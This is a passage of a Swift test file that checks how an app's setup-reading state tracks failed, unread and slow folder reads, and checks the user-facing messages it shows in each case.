    #expect(SetupWords.unread(folder: reading.folderUnread, before: true) == "This folder couldn’t be looked at just now, so its project’s setup isn’t known. This is what it was.")
    // Another folder: nothing of the former one's.
    reading.folderFailed("b") {}
    #expect(reading.view == nil && reading.folderUnread)
    reading.forget()
    #expect(!reading.failed && !reading.folderUnread)
    #expect(SetupWords.unread(folder: false, before: false) == "The setup of this project couldn’t be read.")
    #expect(SetupWords.unread(folder: false, before: true) == "The setup of this project couldn’t be read just now: this is what it was.")
}

@MainActor @Test func aReadingThatTakesAWhileSaysSo() async throws {
    let one = try view()
    let reading = SetupReading()
    let turns = Turns([.success(one)])
    turns.held = true
    let slow = Task { await reading.read("a") { try await turns.next() } }
    for _ in 0..<1000 where !reading.slow { try await Task.sleep(for: .milliseconds(10)) }
    #expect(reading.slow && !reading.known)
    turns.held = false
    await slow.value
    #expect(!reading.slow && reading.known)
}
